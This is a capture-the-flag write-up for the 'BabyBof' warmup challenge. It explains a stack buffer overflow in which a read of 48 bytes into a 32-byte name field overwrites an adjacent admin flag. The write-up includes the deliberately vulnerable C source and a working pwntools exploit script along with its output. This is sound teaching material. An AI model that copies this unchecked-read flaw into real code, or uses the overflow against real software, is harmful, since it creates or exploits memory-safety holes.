# BabyBof — Warmup (pwn, id 77)

- **ID:** 77
- **Category:** warmup
- **Type:** dynamic
- **Service:** `nc warmup-baby-bof.challenges.bsides.shellmates.club 12002`
- **Provided files:** `dist.zip` (`main.c`, `Dockerfile`, binary `chall`)

> Only admins get the flag. Tell me your name.

The service asks for our name and then prints "Admins only." unless we are admin. The good news is that the provided folder contains the full source code. This is an introduction to stack buffer overflows, built around a struct whose fields sit right next to each other in memory.

## The bug in the `user` struct

The vulnerable program is only a few lines long:

```c
struct user {
    char name[32];
    int admin;
};

static void win(void) {
    char buf[128];
    int fd = open("flag.txt", O_RDONLY);
    ssize_t n = read(fd, buf, sizeof(buf));
    if (n > 0) write(1, buf, n);
    _exit(0);
}

int main(void) {
    struct user u = {0};

    printf("Name: ");
    read(0, u.name, 48);

    if (u.admin)
        win();
    puts("Admins only.");
    return 0;
}
```

Two details are enough to understand the exploit. First, the `u` struct places `name` (32 bytes) immediately before `admin` (a 4-byte `int`), so the offset of `admin` is `0x20`, or 32. Second, the read is `read(0, u.name, 48)` even though `name` is only 32 bytes. We can write up to 16 bytes past `name`, which easily covers the 4 bytes of `u.admin`.

The program zero-initializes `u` with `struct user u = {0}`, so `u.admin` is 0 by default. To pass the `if (u.admin)` check, we just need to make that field non-zero: any non-zero value works, not only 1.

Let's take a look at the binary protections:

```text
$ file chall
chall: ELF 64-bit LSB pie executable, x86-64, ..., not stripped

$ checksec --file=chall      # via pwntools : ELF('./chall').checksec()
RELRO: Full RELRO
Stack: No canary found
NX: Enabled
PIE: Enabled
```

PIE does not matter here: we are not redirecting execution to an arbitrary address. We simply modify a neighboring variable on the stack, and the program itself calls `win()`.

![Ghidra — decompilation of main() for BabyBof](img/bsides/ghidra-babybof.png)

*Ghidra screenshot: `main()` calls `win()` when the struct's `admin` field is non-zero.*

## Building the payload

The idea is straightforward. We send:

- 32 arbitrary bytes to fill `name` completely;
- 4 bytes for `admin`, for example `p32(1)` (`\x01\x00\x00\x00`).

Bytes 32 through 35 of the stream therefore land exactly on `u.admin`. A small detail: `p32(1)` is 4 bytes, the exact size of an `int`; using `p64(1)` would write 8 bytes and overwrite further down the stack for no reason. Likewise, we should wait for the `Name: ` prompt with `recvuntil` before sending the payload so that the read consumes our bytes at the right time.

The complete script, in `challenges/warmup/babybof/solve.py`, handles both the remote service and the local binary:

```python
#!/usr/bin/env python3
from pwn import *
import sys, os, re
os.chdir(os.path.dirname(os.path.abspath(__file__)))

context.log_level = 'info'

HOST = "warmup-baby-bof.challenges.bsides.shellmates.club"
PORT = 12002

def main():
    if len(sys.argv) > 1 and sys.argv[1] == "local":
        p = process("./chall")
    else:
        p = remote(HOST, PORT)
    # struct user { char name[32]; int admin; };
    # read(0, u.name, 48) : 32 octets remplissent name, les 4 suivants écrasent admin
    p.recvuntil(b"Name: ")
    p.send(b"A" * 32 + p32(1))
    out = p.recvall(timeout=5)
    print(out.decode(errors="replace"))
    m = re.search(rb"shellmates\{[^}]+\}", out)
    if m:
        print("FLAG:", m.group().decode())

if __name__ == "__main__":
    main()
```

We can run it against the remote service (or pass `local` to test on `./chall`):

```bash
$ python3 solve.py
[+] Opening connection to warmup-baby-bof.challenges.bsides.shellmates.club on port 12002: Done
shellmates{st4ck_n31ghb0urs_c4n_b3_n01sy}
FLAG: shellmates{st4ck_n31ghb0urs_c4n_b3_n01sy}
[*] Closed connection to warmup-baby-bof.challenges.bsides.shellmates.club port 12002
```

When `main()` reaches `if (u.admin)`, the value read from the 4 bytes after `name` is 1, so the condition is true and `win()` opens `flag.txt` and writes it to standard output. The recovered flag is:

```
shellmates{st4ck_n31ghb0urs_c4n_b3_n01sy}
```
